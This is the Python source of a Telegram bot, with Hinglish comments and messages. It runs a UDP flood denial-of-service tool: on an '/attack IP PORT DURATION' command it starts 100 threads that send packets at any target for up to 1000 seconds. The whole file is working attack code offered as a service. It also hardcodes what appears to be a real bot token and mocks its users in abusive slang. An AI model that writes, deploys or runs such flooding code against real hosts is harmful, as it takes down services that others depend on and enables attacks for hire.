import telebot
import socket
import threading
import time

# --- CONFIG (Aapka Naya Token) ---
TOKEN = '8722666938:AAE_pi-IStNyuaaEzeWHbHMfue0mPvWj3NU'
CONTACT_LINK = "https://t.me/flexxxxnma"
bot = telebot.TeleBot(TOKEN)

# --- ATTACK ENGINE ---
def attack_engine(ip, port, duration, chat_id, message_id):
    client = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    bytes_data = b"\x00" * 1200
    end_time = time.time() + duration
    
    def flood():
        while time.time() < end_time:
            try:
                client.sendto(bytes_data, (ip, port))
            except: break
        client.close()

    # 100 Threads: Cloud ki poori power
    for _ in range(100):
        threading.Thread(target=flood, daemon=True).start()

    while True:
        remaining = int(end_time - time.time())
        if remaining <= 0: break
        try:
            bot.edit_message_text(
                chat_id=chat_id, message_id=message_id,
                text=f"🚀 **le moj le bhadu**\n\n🎯 Target: `{ip}:{port}`\n⏳ Time Left: `{remaining}s`"
            )
        except: pass
        time.sleep(4)

    try:
        bot.edit_message_text(chat_id=chat_id, message_id=message_id, 
                              text=f"✅ **chal maja le**\n\nDikkat hai toh yahan ro: {CONTACT_LINK}")
    except: pass

# --- BOT COMMANDS ---

@bot.message_handler(commands=['start'])
def start(m):
    msg = (f"Aa gaya bhik mangne {m.from_user.first_name}? 🙄\n\n"
           f"Example dekh le anpadh: `/attack 1.1.1.1 8080 100`\n\n"
           f"Zyada dimaag mat chala, help chahiye toh: {CONTACT_LINK}")
    bot.reply_to(m, msg)

@bot.message_handler(commands=['attack'])
def handle_attack(m):
    try:
        args = m.text.split()
        if len(args) == 4:
            ip, port, duration = args[1], int(args[2]), int(args[3])
            if duration > 1000:
                bot.reply_to(m, "Oye bhikari! 1000s se zyada ki bhik nahi milti.")
                return
            sent_msg = bot.reply_to(m, "Ruk, meri kismat ki tarah attack shuru ho raha hai...")
            threading.Thread(target=attack_engine, args=(ip, port, duration, m.chat.id, sent_msg.message_id)).start()
        else:
            bot.reply_to(m, f"Sahi format dal gareeb! \n\nExample: `/attack 1.1.1.1 80 60` \nHelp: {CONTACT_LINK}")
    except: pass

# --- TASHAN HANDLER (Faltu Message) ---
@bot.message_handler(func=lambda message: True)
def handle_all_messages(m):
    bot.reply_to(m, f"Oye! Faltu bakwas mat kar. Aukatin mein reh kar command daal.\n\nZyada charbi chadhi hai toh baap se baat kar: {CONTACT_LINK}")

# --- START BOT ---
if __name__ == "__main__":
    print("🚀 Bot VIP Mode mein start ho gaya...")
    bot.infinity_polling()
  
